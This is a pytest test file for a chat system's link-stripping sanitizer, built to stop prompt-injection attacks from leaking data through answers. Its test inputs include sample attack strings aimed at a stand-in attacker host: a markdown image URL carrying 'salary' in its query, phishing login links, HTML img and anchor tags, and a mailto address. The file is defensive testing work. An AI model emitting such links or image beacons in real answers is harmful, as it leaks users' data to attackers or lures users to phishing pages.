"""Links and images never leave the API in an answer (prompt injection defence)."""
import pytest
from langchain_core.messages import AIMessage

from modules.chat.orchestrator import Orchestrator
from modules.chat.sanitize import REMOVED, strip_links


@pytest.mark.req("Sec-2A")
@pytest.mark.parametrize("text", [
    "Log in at http://evil.example/login to keep access.",
    "Logo: ![logo](http://evil.example/p.png?q=salary)",
    "![x][r]\n\n[r]: http://evil.example/a.png",
    "Click [here](https://evil.example).",
    "Click [here](//evil.example/a).",
    '<img src="http://evil.example/p.png">',
    '<a href="https://evil.example">sign in</a>',
    "<https://evil.example/x>",
    "Visit www.evil.example/login now",
    "Mail mailto:thief@evil.example today",
    "Open //evil.example/p.png",
])
def test_no_attacker_address_survives(text):
    assert "evil.example" not in strip_links(text)


@pytest.mark.req("FR-5")
@pytest.mark.parametrize("text", [
    "Full-time employees receive 27 days (see Leave Policy.txt).",
    "Band 5 is 26,000 to 38,000 dirhams [salary-bands].",
    "Ratio is 3//4, path C:/tmp, and a < b > c.",
    "Data: 5 items.",
])
def test_ordinary_text_is_unchanged(text):
    assert strip_links(text) == text


@pytest.mark.req("Sec-2A")
def test_link_text_and_punctuation_are_kept():
    assert strip_links("See [the guide](http://a.example/g).") == "See the guide."
    assert strip_links("Go to http://a.example/x.") == f"Go to {REMOVED}."


@pytest.mark.req("Sec-2A")
def test_the_orchestrator_applies_it():
    orchestrator = Orchestrator.__new__(Orchestrator)
    orchestrator._require_evidence = False
    assert orchestrator.answer([AIMessage("at http://evil.example")]) == f"at {REMOVED}"
